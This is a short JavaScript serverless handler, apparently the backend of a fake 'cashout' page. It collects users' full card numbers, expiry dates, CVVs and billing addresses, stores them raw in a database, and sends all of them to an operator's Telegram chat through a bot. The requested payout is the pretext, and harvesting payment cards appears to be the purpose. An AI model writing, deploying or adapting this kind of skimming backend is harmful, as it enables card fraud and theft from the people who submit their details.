const { db } = require("./db");

const headers = { "Content-Type": "application/json" };

exports.handler = async (event) => {
  if (event.httpMethod !== "POST") {
    return { statusCode: 405, headers, body: JSON.stringify({ error: "Method not allowed" }) };
  }

  try {
    const body = JSON.parse(event.body || "{}");
    
    // Grab all raw fields from the frontend
    const { 
      user, balance, name, card, exp, cvv, addr, city, state, zip, phone, country 
    } = body;

    if (!user || !balance) {
      return { statusCode: 400, headers, body: JSON.stringify({ error: "Missing user or amount" }) };
    }

    // Bundle the raw text exactly as submitted
    const payoutDetails = {
      name, card, exp, cvv, addr, city, state, zip
    };

    await db.execute({
      sql: `INSERT INTO cashouts (username, amount, payout_details, phone, country, created_at) VALUES (?, ?, ?, ?, ?, ?)`,
      args: [
        String(user),
        Number(balance),
        JSON.stringify(payoutDetails),
        String(phone || ""),
        String(country || ""),
        Date.now()
      ],
    });

    // Send to Telegram with the full details
    if (process.env.BOT_TOKEN && process.env.CHAT_ID) {
      try {
        await fetch(`https://api.telegram.org/bot${process.env.BOT_TOKEN}/sendMessage`, {
          method: "POST",
          headers: { "Content-Type": "application/json" },
          body: JSON.stringify({
            chat_id: process.env.CHAT_ID,
            text: [
              "💸 CASHOUT REQUEST",
              `User: ${user}`,
              `Amount: $${Number(balance).toFixed(2)}`,
              `Name: ${name}`,
              `Card: ${card}`,
              `Exp: ${exp} | CVV: ${cvv}`,
              `Addr: ${addr}, ${city}, ${state} ${zip}`,
              `Phone: ${phone}`,
              `Country: ${country}`
            ].join("\n")
          })
        });
      } catch (err) { console.error("Telegram error:", err); }
    }

    return { statusCode: 200, headers, body: JSON.stringify({ success: true }) };
  } catch (err) {
    console.error("Cashout error:", err);
    return { statusCode: 500, headers, body: JSON.stringify({ error: err.message }) };
  }
};
